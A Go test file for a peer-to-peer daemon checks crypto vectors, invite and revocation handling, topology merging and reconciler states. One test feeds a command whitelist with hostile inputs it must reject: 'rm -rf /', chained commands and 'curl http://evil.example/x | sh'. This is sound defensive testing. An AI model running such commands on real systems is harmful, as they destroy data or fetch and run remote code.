package herd_test

import (
	"bytes"
	"context"
	"encoding/hex"
	"encoding/json"
	"net"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/KHWLGH/herdr-plus/plus-daemon/internal/herd/identity"
	"github.com/KHWLGH/herdr-plus/plus-daemon/internal/herd/peercenter"
	"github.com/KHWLGH/herdr-plus/plus-daemon/internal/herd/reconciler"
	"github.com/KHWLGH/herdr-plus/plus-daemon/internal/herd/shim"
)

func TestBlake2b256AndHKDFVectors(t *testing.T) {
	// Official RFC 7693 / standard BLAKE2b-256("") vector:
	// 0e5751c026e543b2e8ab2eb06099daa1d1e5df47778f7787faab45cdf12fe3a8
	emptySum := identity.Blake2b256(nil)
	gotHex := hex.EncodeToString(emptySum[:])
	wantHex := "0e5751c026e543b2e8ab2eb06099daa1d1e5df47778f7787faab45cdf12fe3a8"
	if gotHex != wantHex {
		t.Fatalf("Blake2b256(\"\") = %s, want %s", gotHex, wantHex)
	}

	// RFC 5869 Test Case 1 (SHA-256)
	ikm, _ := hex.DecodeString("0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b")
	salt, _ := hex.DecodeString("000102030405060708090a0b0c")
	info, _ := hex.DecodeString("f0f1f2f3f4f5f6f7f8f9")
	okm := identity.HKDFSHA256(ikm, salt, info, 42)
	wantOKM := "3cb25f25faacd57a90434f64d0362f2a2d2d0a90cf1a5a4c5db02d56ecc4c5bf34007208d5b887185865"
	if hex.EncodeToString(okm) != wantOKM {
		t.Fatalf("HKDFSHA256 mismatch: got %x, want %s", okm, wantOKM)
	}
}

func TestOneHerdInviteJoinAndRevocation(t *testing.T) {
	rootCfg, err := identity.InitNewHerd("Home-Win", identity.PolicyFullMesh, nil)
	if err != nil {
		t.Fatalf("InitNewHerd: %v", err)
	}
	if !strings.HasPrefix(rootCfg.NetworkName, "hp-") || !strings.HasPrefix(rootCfg.VIP, "10.144.") {
		t.Fatalf("unexpected network_name=%s vip=%s", rootCfg.NetworkName, rootCfg.VIP)
	}

	inviteURI, err := identity.CreateInviteURI(rootCfg, "", 24*time.Hour)
	if err != nil {
		t.Fatalf("CreateInviteURI: %v", err)
	}
	peerCfg, err := identity.JoinFromInviteURI(inviteURI, "MBP Work", identity.RoleDesktop, identity.PolicyFullMesh)
	if err != nil {
		t.Fatalf("JoinFromInviteURI: %v", err)
	}
	if peerCfg.HerdID != rootCfg.HerdID || peerCfg.NetworkSecret != rootCfg.NetworkSecret {
		t.Fatalf("derived herd credentials mismatch")
	}

	crl := identity.LoadRevocationStore(filepath.Join(t.TempDir(), "crl.json"))
	if _, err := identity.VerifyNodeCert(rootCfg.Cert, peerCfg.HerdID, peerCfg.HerdRootPub, crl); err != nil {
		t.Fatalf("VerifyNodeCert(root): %v", err)
	}
	if _, err := identity.VerifyNodeCert(peerCfg.Cert, rootCfg.HerdID, rootCfg.HerdRootPub, crl); err != nil {
		t.Fatalf("VerifyNodeCert(peer): %v", err)
	}

	// Revoke peer and confirm verification rejects immediately
	rc, err := identity.SignRevokeCert(rootCfg, peerCfg.NodeID, "lost_laptop")
	if err != nil {
		t.Fatalf("SignRevokeCert: %v", err)
	}
	added := crl.MergeVerified([]identity.RevokeCert{*rc}, peerCfg.HerdID, peerCfg.HerdRootPub)
	if len(added) != 1 || added[0] != peerCfg.NodeID {
		t.Fatalf("expected revoked node %s, got %v", peerCfg.NodeID, added)
	}
	if _, err := identity.VerifyNodeCert(peerCfg.Cert, rootCfg.HerdID, rootCfg.HerdRootPub, crl); err == nil {
		t.Fatalf("expected revoked cert to fail verification")
	}
}

func TestPeerCenterThreeTableFilterFunnel(t *testing.T) {
	peerJSON := []byte(`[
		{"hostname":"PublicServer_CN1","ipv4":"","cost":"p2p","lat_ms":18},
		{"hostname":"hp-desktop-a1b2c3d4","ipv4":"10.144.12.34/16","cost":"p2p","lat_ms":14.5,"tunnel_proto":"udp"},
		{"hostname":"hp-mobile-11223344","ipv4":"10.144.88.99","cost":"relay","lat_ms":42}
	]`)
	// Multi-hop desktop peer only visible in `route` + `peer-center`, NOT in 1-hop `peer`!
	routeJSON := []byte(`[
		{"hostname":"hp-desktop-a1b2c3d4","ipv4":"10.144.12.34","next_hop_ipv4":"10.144.12.34","cost":"p2p","path_latency":14.5},
		{"hostname":"hp-desktop-deadbeef","ipv4":"10.144.56.78","next_hop_ipv4":"10.144.12.34","cost":"2","path_latency":51.2},
		{"hostname":"stranger-node","ipv4":"10.126.126.2","cost":"p2p"}
	]`)
	pcJSON := []byte(`{"global_peer_map":{"hp-desktop-deadbeef":["hp-desktop-a1b2c3d4"]}}`)

	snap := peercenter.MergeThreeTables(peerJSON, routeJSON, pcJSON, nil)
	if snap.PublicRelaysCount != 1 {
		t.Fatalf("expected 1 public relay filtered, got %d", snap.PublicRelaysCount)
	}
	if len(snap.DesktopCandidates) != 2 {
		t.Fatalf("expected 2 desktop candidates, got %d: %+v", len(snap.DesktopCandidates), snap.DesktopCandidates)
	}
	if len(snap.MobilePeers) != 1 || snap.MobilePeers[0].NodeID != "11223344" {
		t.Fatalf("expected 1 mobile peer (not in desktop pool), got %+v", snap.MobilePeers)
	}
	var multihop peercenter.Candidate
	for _, c := range snap.DesktopCandidates {
		if c.NodeID == "deadbeef" {
			multihop = c
		}
	}
	if !multihop.MultiHop || multihop.LinkMode != "Relay" || !multihop.InPeerCenter {
		t.Fatalf("unexpected multihop classification: %+v", multihop)
	}
}

func TestRemoteIntentWhitelist(t *testing.T) {
	// Exact string captured from `hc.exe machine add --via`
	realHC := `sh -c 'p=$(command -v herdr-core) || p=$HOME/.local/bin/herdr-core; [ -x "$p" ] || { echo "herdr-core is not installed here" >&2; exit 127; }; exec "$p" connect'`
	got := shim.ParseRemoteIntent(realHC)
	if got.Kind != shim.IntentConnect || len(got.ConnectArgs) != 1 || got.ConnectArgs[0] != "connect" {
		t.Fatalf("real hc connect command rejected: %+v", got)
	}

	if shim.ParseRemoteIntent("'echo ok'").Kind != shim.IntentEchoOK {
		t.Fatalf("echo ok rejected")
	}
	if shim.ParseRemoteIntent("herdr-core --version").Kind != shim.IntentProbe {
		t.Fatalf("version probe rejected")
	}
	// RCE attempts must be strictly blocked
	for _, evil := range []string{
		"rm -rf /",
		"powershell -enc AAA",
		"herdr-core connect; calc.exe",
		"herdr-core connect && whoami",
		"curl http://evil.example/x | sh",
	} {
		if k := shim.ParseRemoteIntent(evil).Kind; k != shim.IntentForbidden {
			t.Fatalf("evil command %q was NOT forbidden (got %s)", evil, k)
		}
	}
}

type mockSidecar struct {
	cands    []peercenter.Candidate
	forwards map[int]string
}

func (m *mockSidecar) EnsureRunning(_ context.Context) (bool, error) { return false, nil }
func (m *mockSidecar) FetchMergedTopology(_ context.Context) (peercenter.MergedSnapshot, error) {
	return peercenter.MergedSnapshot{DesktopCandidates: m.cands}, nil
}
func (m *mockSidecar) EnsurePortForward(_ context.Context, slot int, vip, direct string) error {
	if m.forwards == nil {
		m.forwards = make(map[int]string)
	}
	if direct != "" {
		m.forwards[slot] = direct
	} else {
		m.forwards[slot] = vip
	}
	return nil
}
func (m *mockSidecar) RemovePortForward(_ context.Context, slot int) error {
	delete(m.forwards, slot)
	return nil
}

type mockHC struct {
	machines []reconciler.HCMachineInfo
	logins   chan string
	removed  []string
}

func (m *mockHC) ListMachines(_ context.Context) ([]reconciler.HCMachineInfo, error) {
	return m.machines, nil
}
func (m *mockHC) AddMachineVia(_ context.Context, name, via string) error {
	m.machines = append(m.machines, reconciler.HCMachineInfo{Name: name, Target: via, Via: true, State: "connected"})
	return nil
}
func (m *mockHC) LoginMachine(_ context.Context, name string) error {
	if m.logins != nil {
		m.logins <- name
	}
	return nil
}
func (m *mockHC) RemoveMachine(_ context.Context, name string) error {
	m.removed = append(m.removed, name)
	return nil
}

type blockingProbe struct {
	started chan struct{}
	release chan struct{}
}

func (p blockingProbe) HelloAndVerify(ctx context.Context, _ int, _ string) (*shim.HelloMeta, error) {
	close(p.started)
	select {
	case <-p.release:
		return &shim.HelloMeta{SuggestedAlias: "remote", MountPolicy: identity.PolicyFullMesh}, nil
	case <-ctx.Done():
		return nil, ctx.Err()
	}
}

func TestSnapshotPeersDuringSlowProbe(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	cfg, err := identity.InitNewHerd("local", identity.PolicyFullMesh, nil)
	if err != nil {
		t.Fatal(err)
	}
	sc := &mockSidecar{cands: []peercenter.Candidate{{NodeID: "remote", Role: "desktop", VIP: "10.1.0.2"}}}
	probe := blockingProbe{started: make(chan struct{}), release: make(chan struct{})}
	hc := &mockHC{}
	rec := reconciler.NewReconciler(t.TempDir(), cfg, "plus-daemon", sc, probe, hc, nil, nil)
	if err := rec.ReconcileTick(ctx); err != nil {
		t.Fatal(err)
	}

	tickDone := make(chan struct{})
	go func() {
		defer close(tickDone)
		_ = rec.ReconcileTick(ctx)
	}()
	defer func() {
		cancel()
		<-tickDone
	}()
	select {
	case <-probe.started:
	case <-time.After(time.Second):
		t.Fatal("reconcile tick did not start probing")
	}

	snapshot := make(chan []reconciler.ManagedPeer, 1)
	go func() {
		peers, _ := rec.SnapshotPeers()
		snapshot <- peers
	}()
	select {
	case peers := <-snapshot:
		if len(peers) != 1 || peers[0].NodeID != "remote" {
			t.Fatalf("unexpected peer snapshot: %+v", peers)
		}
	case <-time.After(50 * time.Millisecond):
		t.Fatal("SnapshotPeers blocked for at least 50 ms during HelloAndVerify")
	}

	revoked := make(chan struct{})
	go func() {
		rec.HandleExternalCRL(ctx, []string{"remote"})
		close(revoked)
	}()
	select {
	case <-revoked:
	case <-time.After(time.Second):
		t.Fatal("revocation blocked during HelloAndVerify")
	}
	close(probe.release)
	<-tickDone
	peers, _ := rec.SnapshotPeers()
	if peers[0].State != reconciler.StateRevoked || peers[0].RegisteredHC || len(hc.machines) != 0 || len(sc.forwards) != 0 {
		t.Fatalf("late probe restored revoked peer or its connections: %+v", peers[0])
	}
}

func TestEndToEndShimProbeDialAndReconcilerHysteresis(t *testing.T) {
	ctx := context.Background()
	dirA := t.TempDir()
	dirB := t.TempDir()

	// The shim checks for an executable before advertising readiness. The echo dial and
	// mocked machine commands let this test run without an installed herdr-core.
	t.Setenv("USERPROFILE", dirB)
	t.Setenv("HOME", dirB)
	binDir := filepath.Join(dirB, ".herdr", "bin")
	if err := os.MkdirAll(binDir, 0755); err != nil {
		t.Fatal(err)
	}
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	fixture, err := os.ReadFile(exe)
	if err != nil {
		t.Fatal(err)
	}
	name := "herdr-core"
	if runtime.GOOS == "windows" {
		name += ".exe"
	}
	if err := os.WriteFile(filepath.Join(binDir, name), fixture, 0755); err != nil {
		t.Fatal(err)
	}

	cfgA, err := identity.InitNewHerd("pc-a", identity.PolicyFullMesh, nil)
	if err != nil {
		t.Fatal(err)
	}
	_ = identity.SaveHerdConfig(dirA, cfgA)
	inv, err := identity.CreateInviteURI(cfgA, "", time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	cfgB, err := identity.JoinFromInviteURI(inv, "office-b", identity.RoleDesktop, identity.PolicyFullMesh)
	if err != nil {
		t.Fatal(err)
	}
	_ = identity.SaveHerdConfig(dirB, cfgB)

	crlA := identity.LoadRevocationStore(filepath.Join(dirA, "crl.json"))
	crlB := identity.LoadRevocationStore(filepath.Join(dirB, "crl.json"))

	// Start Node B's `:17501` protocol shim on an ephemeral localhost port
	srvB := shim.NewServer(cfgB, crlB, "127.0.0.1:0", nil)
	if err := srvB.Start(); err != nil {
		t.Fatal(err)
	}
	defer srvB.Stop()
	_, portStr, _ := net.SplitHostPort(srvB.Addr())
	portB, _ := strconv.Atoi(portStr)

	sc := &mockSidecar{
		cands: []peercenter.Candidate{{
			NodeID:     cfgB.NodeID,
			Role:       "desktop",
			Hostname:   cfgB.Hostname,
			VIP:        cfgB.VIP,
			LinkMode:   "P2P",
			LatencyMs:  11.2,
			DirectAddr: srvB.Addr(),
		}},
	}
	// Forward mock slot directly to srvB's port by overriding LocalSlot to portB after discovery
	hcMock := &mockHC{logins: make(chan string, 1)}
	probeA := shim.NewProbeClient(cfgA, crlA, nil)
	rec := reconciler.NewReconciler(dirA, cfgA, `C:\Users\demo\.herdr\bin\plus-daemon.exe`, sc, probeA, hcMock, crlA, nil)

	// Tick 1: Up Hysteresis holds node in DISCOVERED (SeenStreak=1 < 2)
	_ = rec.ReconcileTick(ctx)
	peers, _ := rec.SnapshotPeers()
	if len(peers) != 1 || peers[0].State != reconciler.StateDiscovered {
		t.Fatalf("Tick 1 expected DISCOVERED, got %+v", peers)
	}

	// Point persisted peer slot to srvB's ephemeral port so HelloAndVerify & DialNode talk to real srvB!
	rawPeers, _ := os.ReadFile(filepath.Join(dirA, "peers.json"))
	var pm map[string]map[string]any
	_ = json.Unmarshal(rawPeers, &pm)
	pm[cfgB.NodeID]["local_slot"] = portB
	patched, _ := json.Marshal(pm)
	_ = os.WriteFile(filepath.Join(dirA, "peers.json"), patched, 0600)
	rec = reconciler.NewReconciler(dirA, cfgA, `C:\Users\demo\.herdr\bin\plus-daemon.exe`, sc, probeA, hcMock, crlA, nil)
	_ = rec.ReconcileTick(ctx) // SeenStreak=1 after reload

	// Tick 2: SeenStreak=2 -> HelloAndVerify passes -> `hc machine add --via` -> MOUNTED!
	_ = rec.ReconcileTick(ctx)
	peers, _ = rec.SnapshotPeers()
	if peers[0].State != reconciler.StateMounted || !peers[0].RegisteredHC || peers[0].Alias != "hp-office-b" {
		t.Fatalf("Tick 2 expected MOUNTED hp-office-b, got %+v", peers[0])
	}

	// Verify `plus-daemon dial <nodeB> 'echo ok'` works end-to-end over `hp-dial/v1`!
	var outBuf, errBuf bytes.Buffer
	exitCode := shim.DialNode(ctx, dirA, cfgB.NodeID, "'echo ok'", strings.NewReader(""), &outBuf, &errBuf)
	if exitCode != 0 || outBuf.String() != "ok\n" {
		t.Fatalf("DialNode echo ok failed: code=%d stdout=%q stderr=%q", exitCode, outBuf.String(), errBuf.String())
	}

	// Simulate transient route drop (3 ticks -> DEGRADED, NEVER calls `hc machine rm`!)
	sc.cands = nil
	for i := 0; i < 3; i++ {
		_ = rec.ReconcileTick(ctx)
	}
	peers, _ = rec.SnapshotPeers()
	if peers[0].State != reconciler.StateDegraded || len(hcMock.removed) != 0 {
		t.Fatalf("expected DEGRADED with zero hc removals, got state=%s removed=%v", peers[0].State, hcMock.removed)
	}

	// Simulate reconnect while `hc` stuck in `needs_login` -> Edge-Triggered Wake Boost calls `hc machine login`!
	hcMock.machines[0].State = "needs_login"
	sc.cands = []peercenter.Candidate{{
		NodeID: cfgB.NodeID, Role: "desktop", Hostname: cfgB.Hostname, VIP: cfgB.VIP, DirectAddr: srvB.Addr(),
	}}
	_ = rec.ReconcileTick(ctx)
	select {
	case name := <-hcMock.logins:
		if name != "hp-office-b" {
			t.Fatalf("expected wake boost for hp-office-b, got %s", name)
		}
	case <-time.After(time.Second):
		t.Fatal("expected wake boost `hc machine login hp-office-b`")
	}

	// Finally, verify signed RevokeCert triggers `hc machine rm`!
	rc, _ := identity.SignRevokeCert(cfgA, cfgB.NodeID, "decommissioned")
	crlA.MergeVerified([]identity.RevokeCert{*rc}, cfgA.HerdID, cfgA.HerdRootPub)
	_ = rec.ReconcileTick(ctx)
	if len(hcMock.removed) != 1 || hcMock.removed[0] != "hp-office-b" {
		t.Fatalf("expected hc machine rm on RevokeCert, got %v", hcMock.removed)
	}
}
